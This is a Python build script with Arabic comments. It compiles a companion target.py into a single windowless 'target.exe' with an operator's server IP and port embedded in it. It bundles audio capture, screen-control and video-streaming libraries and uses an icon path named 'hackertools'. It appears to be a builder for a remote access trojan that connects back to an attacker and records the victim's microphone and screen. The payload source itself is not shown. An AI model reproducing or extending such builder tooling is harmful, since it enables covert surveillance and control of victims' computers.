#!/usr/bin/env python3
"""
بناء target.exe واحد فقط — IP و Port متحقنين جوه الملف نفسه.
مفيش config.ini ولا أي ملفات جانبية.
"""

import os
import sys
import re
import subprocess
import shutil
import ipaddress
import tempfile

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TARGET_PY = os.path.join(BASE_DIR, "target.py")
BUILD_DIR = os.path.join(BASE_DIR, "build_output")

def is_valid_ip_or_domain(value: str) -> bool:
    """يتحقق مما إذا كانت القيمة عنوان IPv4 صحيح أو اسم Domain صحيح."""
    value = value.strip()
    if not value:
        return False

    # 1. التحقق من أنه عنوان IP صحيح
    try:
        ipaddress.IPv4Address(value)
        return True
    except ValueError:
        pass

    # 2. التحقق من أنه Domain صحيح (بدون http:// أو مسارات أو بورت)
    # الطول الكلي لا يتجاوز 253 حرف، وكل label بين 1 و 63 حرف
    if len(value) > 253:
        return False

    # إزالة نقطة نهائية اختيارية مثل example.com.
    domain = value[:-1] if value.endswith(".") else value
    labels = domain.split(".")

    # يُفضّل وجود جزء واحد على الأقل (أو أكثر للـ FQDN؛ عدّل >= 1 إلى >= 2 إذا أردت اشتراط TLD)
    if len(labels) < 2:
        return False

    label_regex = re.compile(r"^[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?$")
    return all(label_regex.match(label) for label in labels)


def ask_settings():
    print("=" * 55)
    print("  Target EXE Builder (single file)")
    print("=" * 55)

    while True:
        host = input("Enter Server IP or Domain (e.g. 192.168.1.10 or app.example.com): ").strip()
        if is_valid_ip_or_domain(host):
            break
        print("[!] Invalid IP or Domain, try again.")

    while True:
        port_str = input("Enter Server Port (default 4000): ").strip() or "4000"
        if port_str.isdigit() and 1 <= int(port_str) <= 65535:
            port = int(port_str)
            break
        print("[!] Invalid port, try again.")

    return host, port


def patch_source(host, port):
    """يقرأ target.py، يستبدل ip/host و port، ويحفظ نسخة مؤقتة."""
    with open(TARGET_PY, "r", encoding="utf-8") as f:
        src = f.read()

    # استبدال سطر ip = "..." أو ip = '...'
    # نستخدم lambda لتفادي أي مشاكل مع backslashes في الاستبدال
    src_new, n1 = re.subn(
        r'^ip\s*=\s*["\'].*?["\']',
        lambda _: f'ip = "{host}"',
        src,
        count=1,
        flags=re.MULTILINE,
    )

    # استبدال سطر port = ...
    src_new, n2 = re.subn(
        r'^port\s*=\s*\d+',
        lambda _: f'port = {port}',
        src_new,
        count=1,
        flags=re.MULTILINE,
    )

    if n1 == 0 or n2 == 0:
        print("[!] Could not find 'ip = ...' or 'port = ...' line in target.py")
        sys.exit(1)

    tmp_path = os.path.join(BASE_DIR, "_target_build_tmp.py")
    with open(tmp_path, "w", encoding="utf-8") as f:
        f.write(src_new)

    print(f"[+] Patched: host={host}, port={port}")
    return tmp_path


def ensure_pyinstaller():
    try:
        import PyInstaller  # noqa
        print("[+] PyInstaller already installed.")
    except ImportError:
        print("[*] Installing PyInstaller ...")
        subprocess.check_call([sys.executable, "-m", "pip", "install", "pyinstaller"])


def build_exe(tmp_py):
    cmd = [
        sys.executable, "-m", "PyInstaller",
        "--onefile",
        "--noconsole",
        "--name", "target",
        "--distpath", BUILD_DIR,
        "--workpath", os.path.join(BUILD_DIR, "work"),
        "--specpath", BUILD_DIR,
        "--hidden-import", "sounddevice",
        "--hidden-import", "scipy.io.wavfile",
        "--hidden-import", "pyautogui",
        "--hidden-import", "vidstream",
        "--collect-submodules", "vidstream",
        "--collect-submodules", "pyautogui",
        "--collect-submodules", "sounddevice",
        "--collect-data", "vidstream",
        "--icon", "I:\share\hackertools\\icon.ico",
        tmp_py,
    ]
    print("[*] Building exe ...")
    subprocess.check_call(cmd)

    exe_name = "target.exe" if os.name == "nt" else "target"
    exe_path = os.path.join(BUILD_DIR, exe_name)
    if os.path.exists(exe_path):
        size_mb = os.path.getsize(exe_path) / (1024 * 1024)
        print("\n" + "=" * 55)
        print(f"[+] DONE: {exe_path}  ({size_mb:.1f} MB)")
        print("=" * 55)
    else:
        print("[!] Build finished but exe not found — check PyInstaller output.")


def main():
    if not os.path.exists(TARGET_PY):
        print(f"[!] {TARGET_PY} not found next to build.py")
        sys.exit(1)

    if os.path.exists(BUILD_DIR):
        shutil.rmtree(BUILD_DIR)
    os.makedirs(BUILD_DIR, exist_ok=True)

    ip, port = ask_settings()
    tmp_py = patch_source(ip, port)
    try:
        ensure_pyinstaller()
        build_exe(tmp_py)
    finally:
        # مسح النسخة المؤقتة دايماً
        if os.path.exists(tmp_py):
            os.remove(tmp_py)


if __name__ == "__main__":
    main()